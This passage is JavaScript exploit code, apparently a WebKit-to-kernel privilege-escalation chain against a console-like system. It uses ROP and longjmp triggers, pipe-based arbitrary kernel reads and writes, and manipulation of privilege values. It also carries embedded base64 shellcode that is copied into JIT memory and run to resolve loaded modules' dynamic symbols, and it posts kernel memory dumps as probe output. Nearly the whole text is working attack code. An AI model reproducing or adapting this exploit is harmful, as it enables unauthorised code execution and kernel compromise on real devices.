probePost('p12esc2-seg-webkit', `rv=0x${hex32(p12DlRv593)}|h=0x${hex32(p12WebKitHnd)}|base=0x${p12WebKitBase.toString(16)}|s0=0x${p12fdReadQ(0x19000 + 0x108).toString(16)}+0x${hex32(stage_view.getUint32(0x19000 + 0x110, true))}|s1=0x${p12fdReadQ(0x19000 + 0x118).toString(16)}+0x${hex32(stage_view.getUint32(0x19000 + 0x120, true))}|s2=0x${p12fdReadQ(0x19000 + 0x128).toString(16)}+0x${hex32(stage_view.getUint32(0x19000 + 0x130, true))}|s3=0x${p12fdReadQ(0x19000 + 0x138).toString(16)}+0x${hex32(stage_view.getUint32(0x19000 + 0x140, true))}|k1=${k1Count}`);
stage_write64(stage_view, 0x19000, 0x160n);
p12_frame(593, p12LibcHnd, stage.backing + 0x19000, 0, 0, 0, 0); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12DlRv593 = stage_view.getUint32(RESULT_OFF, true);
p12LibcS1 = p12fdReadQ(0x19000 + 0x118); p12LibcS1Sz = BigInt(stage_view.getUint32(0x19000 + 0x120, true));
p12LibcS2 = p12fdReadQ(0x19000 + 0x128); p12LibcS2Sz = BigInt(stage_view.getUint32(0x19000 + 0x130, true));
p12LibcS3 = p12fdReadQ(0x19000 + 0x138); p12LibcS3Sz = BigInt(stage_view.getUint32(0x19000 + 0x140, true));
probePost('p12esc2-seg-libc', `rv=0x${hex32(p12DlRv593)}|h=0x${hex32(p12LibcHnd)}|s0=0x${p12fdReadQ(0x19000 + 0x108).toString(16)}+0x${hex32(stage_view.getUint32(0x19000 + 0x110, true))}|s1=0x${p12fdReadQ(0x19000 + 0x118).toString(16)}+0x${hex32(stage_view.getUint32(0x19000 + 0x120, true))}|s2=0x${p12fdReadQ(0x19000 + 0x128).toString(16)}+0x${hex32(stage_view.getUint32(0x19000 + 0x130, true))}|s3=0x${p12fdReadQ(0x19000 + 0x138).toString(16)}+0x${hex32(stage_view.getUint32(0x19000 + 0x140, true))}|k1=${k1Count}`);
stage_write64(stage_view, 0x19000, 0x160n);
p12_frame(593, p12LkHnd, stage.backing + 0x19000, 0, 0, 0, 0); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12DlRv593 = stage_view.getUint32(RESULT_OFF, true);
p12LkS1 = p12fdReadQ(0x19000 + 0x118); p12LkS1Sz = BigInt(stage_view.getUint32(0x19000 + 0x120, true));
p12LkS2 = p12fdReadQ(0x19000 + 0x128); p12LkS2Sz = BigInt(stage_view.getUint32(0x19000 + 0x130, true));
p12LkS3 = p12fdReadQ(0x19000 + 0x138); p12LkS3Sz = BigInt(stage_view.getUint32(0x19000 + 0x140, true));
probePost('p12esc2-seg-libkernel', `rv=0x${hex32(p12DlRv593)}|h=0x${hex32(p12LkHnd)}|base=0x${p12LkBase.toString(16)}|s0=0x${p12fdReadQ(0x19000 + 0x108).toString(16)}+0x${hex32(stage_view.getUint32(0x19000 + 0x110, true))}|s1=0x${p12fdReadQ(0x19000 + 0x118).toString(16)}+0x${hex32(stage_view.getUint32(0x19000 + 0x120, true))}|s2=0x${p12fdReadQ(0x19000 + 0x128).toString(16)}+0x${hex32(stage_view.getUint32(0x19000 + 0x130, true))}|s3=0x${p12fdReadQ(0x19000 + 0x138).toString(16)}+0x${hex32(stage_view.getUint32(0x19000 + 0x140, true))}|k1=${k1Count}`);
stage_write64(stage_view, 0x19000, 0x160n);
p12_frame(593, p12NetHnd, stage.backing + 0x19000, 0, 0, 0, 0); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12DlRv593 = stage_view.getUint32(RESULT_OFF, true);
p12NetS1 = p12fdReadQ(0x19000 + 0x118); p12NetS1Sz = BigInt(stage_view.getUint32(0x19000 + 0x120, true));
p12NetS2 = p12fdReadQ(0x19000 + 0x128); p12NetS2Sz = BigInt(stage_view.getUint32(0x19000 + 0x130, true));
p12NetS3 = p12fdReadQ(0x19000 + 0x138); p12NetS3Sz = BigInt(stage_view.getUint32(0x19000 + 0x140, true));
probePost('p12esc2-seg-net', `rv=0x${hex32(p12DlRv593)}|h=0x${hex32(p12NetHnd)}|base=0x${p12NetBase.toString(16)}|s0=0x${p12fdReadQ(0x19000 + 0x108).toString(16)}+0x${hex32(stage_view.getUint32(0x19000 + 0x110, true))}|s1=0x${p12fdReadQ(0x19000 + 0x118).toString(16)}+0x${hex32(stage_view.getUint32(0x19000 + 0x120, true))}|s2=0x${p12fdReadQ(0x19000 + 0x128).toString(16)}+0x${hex32(stage_view.getUint32(0x19000 + 0x130, true))}|s3=0x${p12fdReadQ(0x19000 + 0x138).toString(16)}+0x${hex32(stage_view.getUint32(0x19000 + 0x140, true))}|k1=${k1Count}`);
stage_write64(stage_view, p12rtOut, p12PrivOld);
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x800n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + p12rtScr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
stage_write64(stage_view, p12rtHdr + 0x00, 0x0000000000000000n); stage_write64(stage_view, p12rtHdr + 0x08, 0x0000400000000000n); stage_write64(stage_view, p12rtHdr + 0x10, p12esc2Dynlib + 0x140n);
p12_frame(4, p12fdHitFd, stage.backing + p12rtHdr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x400n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(4, p12fdHitFd, stage.backing + p12rtOut, 8); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12PrivRw = stage_view.getUint32(RESULT_OFF, true);
probePost('p12esc2-priv-restore', `wr=0x${hex32(p12PrivRw)}|val=0x${p12PrivOld.toString(16)}|k1=${k1Count}`);
stage_write64(stage_view, 0x1A000, 0n);
const p12DynSc = Array.from(atob('8w8e+kmJ+0G4EAAAAEiLfwhJiwNJi1MQTDnATA9GwEiFwA+EnAIAAEFXTI2KgAAAADH2TYnCQVZMiclmD+/AQVVBVFW9YAAAAFNJichIidBJKdBBg+AQdA9IjUIQDxECSDnIdBMPHwAPEQBIg8AgDxFA8Eg5yHXwSIsHTItHCEg9//8AAA+GJgEAAEmJ7EkpxEmD+H8PhhYBAABMiVQk+E2JxkmJ10mJxUUxwDHbSYtVAEiD+kAPhkQBAABMjZIQAQCQSYH6DwEAAA+GZAEAAIP7BA+ewkWFwA+EBQEAAITSD4X9AAAASccHAQAAAEyLVCT4TIn6TI2gAAQAAEmJRwgPH4AAAAAATIsASItYCE2FwA+EmQAAAEiDQngBSYP4AnR9SYP4Aw+EqwAAAEmD+AQPhKcAAABJg/gFD4TqAAAASYP4Bg+EGAEAAEmD+AcPhBcBAABJg/gID4QWAQAASYP4CQ+ELgEAAEmD+AoPhC0BAABJg/gLD4Q1AQAASYP4DA+EIgEAAEmD+BcPhCoBAABJgfj1/v9vdQpIiVo46wRIiVpgSIPAEEw54A+FV////0iDxgFIg8cQTInKSIPpgEw51g+DtQAAAEmD6YDpeP7//2YPH0QAAEiJWmjrxkiJWjDrwEiDwAhJjRQESTnWD4Ox/v//TItUJPjrtQ8fQABMjVL8SYP6A3YGSIP6CnUkg8MBSYPFEIP7Bg+Ex/7//0G4AQAAAOmD/v//SIlaEOlw////SIP6C0EPlMJIgfr1/v9vD5TCQQjSdcWDwwFJg8UQg/sGD4VT/v//RInS6XP+//9IiVoY6Tj///9IiVpA6S////9IiVpI6Sb///9IuIh3ZlVEMyIRW11JiUMYQVxBXUFeQV/DSIlaUOkE////SIlaIOn7/v//SIlacOny/v//SIlaKOnp/v//SIlaWOng/v//SLiId2ZVRDMiEUmJQxjD'), (c) => c.charCodeAt(0));
const p12DynSc2 = Array.from(atob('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'), (c) => c.charCodeAt(0));
for (p12SegI = 0; p12SegI < 0x700; p12SegI++) stage_raw[0x1A000 + p12SegI] = 0;
for (p12SegI = 0; p12SegI < p12DynSc2.length; p12SegI++) stage_raw[0x1A000 + p12SegI] = p12DynSc2[p12SegI];
for (p12SegI = 0; p12SegI < 0x600; p12SegI++) stage_raw[0x1B200 + p12SegI] = 0;
p12SegPairs = [p12LkS1, p12LkS1Sz, p12LkS2, p12LkS2Sz, p12LkS3, p12LkS3Sz, p12LibcS1, p12LibcS1Sz, p12LibcS2, p12LibcS2Sz, p12LibcS3, p12LibcS3Sz, p12NetS1, p12NetS1Sz, p12NetS2, p12NetS2Sz, p12NetS3, p12NetS3Sz, p12WebS1, p12WebS1Sz, p12WebS2, p12WebS2Sz, p12WebS3, p12WebS3Sz];
for (p12SegI = 0; p12SegI < 24; p12SegI++) stage_write64(stage_view, 0x1B100 + p12SegI * 8, BigInt(p12SegPairs[p12SegI]));
stage_write64(stage_view, 0x1B000, 12n);
stage_write64(stage_view, 0x1B008, BigInt(stage.backing) + 0x1B100n);
stage_write64(stage_view, 0x1B010, BigInt(stage.backing) + 0x1B200n);
stage_write64(stage_view, 0x1B018, 0n);
p12_frame(4, p12JxNewWfd, stage.backing + 0x1A000, 0x700); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12DynScWr = stage_view.getUint32(RESULT_OFF, true);
p12_frame(3, p12JxNewRfd, p12JxRwNum, 0x700); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12DynScRd = stage_view.getUint32(RESULT_OFF, true);
probePost('p12esc2-dynsc-copy', `wr=0x${hex32(p12DynScWr)}|rd=0x${hex32(p12DynScRd)}|k1=${k1Count}`);
triggerK1(stage.backing + 0x1B000, p12JxRxNum);
p12DynScMarker = p12fdReadQ(0x1B018);
probePost('p12esc2-dynsc-run', `marker=0x${p12DynScMarker.toString(16)}|k1=${k1Count}`);
for (p12DynResI = 0; p12DynResI < 12; p12DynResI++) {
p12DynResOff = 0x1B200 + p12DynResI * 0x80;
probePost('p12esc2-dynres-' + p12DynResI, `found=0x${hex32(stage_view.getUint32(p12DynResOff, true))}|addr=0x${p12fdReadQ(p12DynResOff + 0x08).toString(16)}|strtab=0x${p12fdReadQ(p12DynResOff + 0x10).toString(16)}|sym=0x${p12fdReadQ(p12DynResOff + 0x18).toString(16)}|strsz=0x${p12fdReadQ(p12DynResOff + 0x20).toString(16)}|syment=0x${p12fdReadQ(p12DynResOff + 0x28).toString(16)}|hash=0x${p12fdReadQ(p12DynResOff + 0x30).toString(16)}|gnu=0x${p12fdReadQ(p12DynResOff + 0x38).toString(16)}|rela=0x${p12fdReadQ(p12DynResOff + 0x40).toString(16)}|relasz=0x${p12fdReadQ(p12DynResOff + 0x48).toString(16)}|relaent=0x${p12fdReadQ(p12DynResOff + 0x50).toString(16)}|jmprel=0x${p12fdReadQ(p12DynResOff + 0x58).toString(16)}|pltrelsz=0x${p12fdReadQ(p12DynResOff + 0x60).toString(16)}|pltgot=0x${p12fdReadQ(p12DynResOff + 0x68).toString(16)}|init=0x${p12fdReadQ(p12DynResOff + 0x70).toString(16)}|cnt=0x${p12fdReadQ(p12DynResOff + 0x78).toString(16)}|k1=${k1Count}`);
}
function p12StageStr(off, max) { let s = ''; for (let i = 0; i < max; i++) { const c = stage_raw[off + i]; if (c === 0) break; if (c >= 32 && c < 127) s += String.fromCharCode(c); } return s; }
function p12R536(off) {
  return `rv=0x${hex32(stage_view.getUint32(RESULT_OFF, true))}|name=${p12StageStr(off, 0x80)}|h=0x${p12fdReadQ(off + 0x80).toString(16)}|q88=0x${p12fdReadQ(off + 0x88).toString(16)}|q90=0x${p12fdReadQ(off + 0x90).toString(16)}|q94=0x${p12fdReadQ(off + 0x94).toString(16)}|q98=0x${p12fdReadQ(off + 0x98).toString(16)}|qA0=0x${p12fdReadQ(off + 0xA0).toString(16)}|qA8=0x${p12fdReadQ(off + 0xA8).toString(16)}|qB0=0x${p12fdReadQ(off + 0xB0).toString(16)}|qB8=0x${p12fdReadQ(off + 0xB8).toString(16)}|qC0=0x${p12fdReadQ(off + 0xC0).toString(16)}|qC8=0x${p12fdReadQ(off + 0xC8).toString(16)}|qD0=0x${p12fdReadQ(off + 0xD0).toString(16)}|cnt198=0x${hex32(stage_view.getUint32(off + 0x198, true))}|seg0=0x${p12fdReadQ(off + 0xD8).toString(16)}+0x${p12fdReadQ(off + 0xE0).toString(16)}|seg1=0x${p12fdReadQ(off + 0xF0).toString(16)}+0x${p12fdReadQ(off + 0xF8).toString(16)}|depcnt=0x${hex32(stage_view.getUint32(off + 0x5A0, true))}|dep0=0x${p12fdReadQ(off + 0x1A0).toString(16)}|dep1=0x${p12fdReadQ(off + 0x1A8).toString(16)}|dep2=0x${p12fdReadQ(off + 0x1B0).toString(16)}|dep3=0x${p12fdReadQ(off + 0x1B8).toString(16)}`;
}
stage_raw.fill(0, 0x17000, 0x17000 + 0xA58);
p12_frame(536, p12fdPid, p12LkHnd, stage.backing + 0x17000, 0, 0, 0); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
probePost('p12esc2-s536-lk', p12R536(0x17000));
stage_raw.fill(0, 0x18000, 0x18000 + 0xA58);
p12_frame(536, p12fdPid, p12WebKitHnd, stage.backing + 0x18000, 0, 0, 0); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
probePost('p12esc2-s536-wk', p12R536(0x18000));
stage_raw.fill(0, 0x19000, 0x19000 + 0xA58);
p12_frame(536, p12fdPid, p12LibcHnd, stage.backing + 0x19000, 0, 0, 0); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
probePost('p12esc2-s536-libc', p12R536(0x19000));
stage_raw.fill(0, 0x1A000, 0x1A000 + 0xA58);
p12_frame(536, p12fdPid, p12NetHnd, stage.backing + 0x1A000, 0, 0, 0); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
probePost('p12esc2-s536-net', p12R536(0x1A000));
stage_view.setUint32(0x17B00, 0, true);
p12_frame(604, p12fdPid, p12LkHnd, stage.backing + 0x17000, 0, stage.backing + 0x17B00, 0); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12S604Rv = stage_view.getUint32(RESULT_OFF, true); p12S604Len = stage_view.getUint32(0x17B00, true);
probePost('p12esc2-s604-lk-len', `rv=0x${hex32(p12S604Rv)}|len=0x${hex32(p12S604Len)}|buf0=0x${p12fdReadQ(0x17000).toString(16)}`);
stage_view.setUint32(0x18B00, 0, true);
p12_frame(604, p12fdPid, p12WebKitHnd, stage.backing + 0x18000, 0, stage.backing + 0x18B00, 0); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
probePost('p12esc2-s604-wk-len', `rv=0x${hex32(stage_view.getUint32(RESULT_OFF, true))}|len=0x${hex32(stage_view.getUint32(0x18B00, true))}`);
stage_view.setUint32(0x19B00, 0, true);
p12_frame(604, p12fdPid, p12LibcHnd, stage.backing + 0x19000, 0, stage.backing + 0x19B00, 0); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
probePost('p12esc2-s604-libc-len', `rv=0x${hex32(stage_view.getUint32(RESULT_OFF, true))}|len=0x${hex32(stage_view.getUint32(0x19B00, true))}`);
stage_view.setUint32(0x1AB00, 0, true);
p12_frame(604, p12fdPid, p12NetHnd, stage.backing + 0x1A000, 0, stage.backing + 0x1AB00, 0); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
probePost('p12esc2-s604-net-len', `rv=0x${hex32(stage_view.getUint32(RESULT_OFF, true))}|len=0x${hex32(stage_view.getUint32(0x1AB00, true))}`);
if (p12S604Len > 0 && p12S604Len <= 0x6000) {
  stage_raw.fill(0, 0x17000, 0x17000 + p12S604Len);
  stage_view.setUint32(0x17B00, 0, true);
  p12_frame(604, p12fdPid, p12LkHnd, stage.backing + 0x17000, 0xffffffff, stage.backing + 0x17B00, 0); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
  p12S604DumpRv = stage_view.getUint32(RESULT_OFF, true); p12S604DumpLen = stage_view.getUint32(0x17B00, true);
  p12S604Str = '';
  for (p12S604I = 0; p12S604I < 64 && p12S604I < p12S604Len; p12S604I++) p12S604Str += (stage_raw[0x17000 + p12S604I] < 16 ? '0' : '') + stage_raw[0x17000 + p12S604I].toString(16);
  probePost('p12esc2-s604-lk-dump', `rv=0x${hex32(p12S604DumpRv)}|len=0x${hex32(p12S604DumpLen)}|hex=${p12S604Str}|str=${p12StageStr(0x17000, 0x80)}`);
}
// Reusable kernel read (payload B header rewrite via control pipe C): read loader context at proc+0x3e8 (p12esc2Dynlib)
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x800n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + p12rtScr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
stage_write64(stage_view, p12rtHdr + 0x00, 0x0000020000000200n); stage_write64(stage_view, p12rtHdr + 0x08, 0x0000400000000000n); stage_write64(stage_view, p12rtHdr + 0x10, p12esc2Dynlib);
p12_frame(4, p12fdHitFd, stage.backing + p12rtHdr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x400n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + 0x17000, 0x200); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12S604Rv = stage_view.getUint32(RESULT_OFF, true);
probePost('p12esc2-dynctx-rd', `rd=0x${hex32(p12S604Rv)}|ctx=0x${p12esc2Dynlib.toString(16)}|q0=0x${p12fdReadQ(0x17000).toString(16)}|q8=0x${p12fdReadQ(0x17008).toString(16)}|k1=${k1Count}`);
p12DynOut = '';
for (p12SegI = 0; p12SegI < 0x200; p12SegI += 8) { if (p12fdReadQ(0x17000 + p12SegI) !== 0n && p12DynOut.length < 1600) p12DynOut += '|' + p12SegI.toString(16) + '=' + p12fdReadQ(0x17000 + p12SegI).toString(16); }
probePost('p12esc2-dynctx-q', p12DynOut.slice(0, 1700));
p12DynListHead = p12fdReadQ(0x17000); p12DynPrimary = p12fdReadQ(0x17018);
probePost('p12esc2-dynctx-ptrs', `list=0x${p12DynListHead.toString(16)}|primary=0x${p12DynPrimary.toString(16)}|okL=${p12FdOk(p12DynListHead) ? 1 : 0}|okP=${p12FdOk(p12DynPrimary) ? 1 : 0}|k1=${k1Count}`);
// Read first module record (ctx->list head, next at+0, handle at+0x28)
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x800n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + p12rtScr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
stage_write64(stage_view, p12rtHdr + 0x00, 0x0000020000000200n); stage_write64(stage_view, p12rtHdr + 0x08, 0x0000400000000000n); stage_write64(stage_view, p12rtHdr + 0x10, p12DynListHead);
p12_frame(4, p12fdHitFd, stage.backing + p12rtHdr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x400n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + 0x17000, 0x200); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12DynModRd = stage_view.getUint32(RESULT_OFF, true); p12DynNext = p12fdReadQ(0x17000);
probePost('p12esc2-dynmod0-hdr', `rd=0x${hex32(p12DynModRd)}|addr=0x${p12DynListHead.toString(16)}|next=0x${p12DynNext.toString(16)}|h=0x${p12fdReadQ(0x17028).toString(16)}|q8=0x${p12fdReadQ(0x17008).toString(16)}|q18=0x${p12fdReadQ(0x17018).toString(16)}|q40=0x${p12fdReadQ(0x17040).toString(16)}|q48=0x${p12fdReadQ(0x17048).toString(16)}|q50=0x${p12fdReadQ(0x17050).toString(16)}|q60=0x${p12fdReadQ(0x17060).toString(16)}|q78=0x${p12fdReadQ(0x17078).toString(16)}|q80=0x${p12fdReadQ(0x17080).toString(16)}|q88=0x${p12fdReadQ(0x17088).toString(16)}|q90=0x${p12fdReadQ(0x17090).toString(16)}|q98=0x${p12fdReadQ(0x17098).toString(16)}|q148=0x${p12fdReadQ(0x17148).toString(16)}|q150=0x${p12fdReadQ(0x17150).toString(16)}|q158=0x${p12fdReadQ(0x17158).toString(16)}|k1=${k1Count}`);
p12DynOut = '';
for (p12SegI = 0; p12SegI < 0x100; p12SegI += 8) { if (p12fdReadQ(0x17000 + p12SegI) !== 0n && p12DynOut.length < 1600) p12DynOut += '|' + p12SegI.toString(16) + '=' + p12fdReadQ(0x17000 + p12SegI).toString(16); }
probePost('p12esc2-dynmod0-q0', p12DynOut.slice(0, 1700));
p12DynOut = '';
for (p12SegI = 0x100; p12SegI < 0x200; p12SegI += 8) { if (p12fdReadQ(0x17000 + p12SegI) !== 0n && p12DynOut.length < 1600) p12DynOut += '|' + p12SegI.toString(16) + '=' + p12fdReadQ(0x17000 + p12SegI).toString(16); }
probePost('p12esc2-dynmod0-q1', p12DynOut.slice(0, 1700));
// Read primary module record pointed by ctx+0x18
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x800n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + p12rtScr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
stage_write64(stage_view, p12rtHdr + 0x00, 0x0000020000000200n); stage_write64(stage_view, p12rtHdr + 0x08, 0x0000400000000000n); stage_write64(stage_view, p12rtHdr + 0x10, p12DynPrimary);
p12_frame(4, p12fdHitFd, stage.backing + p12rtHdr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x400n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
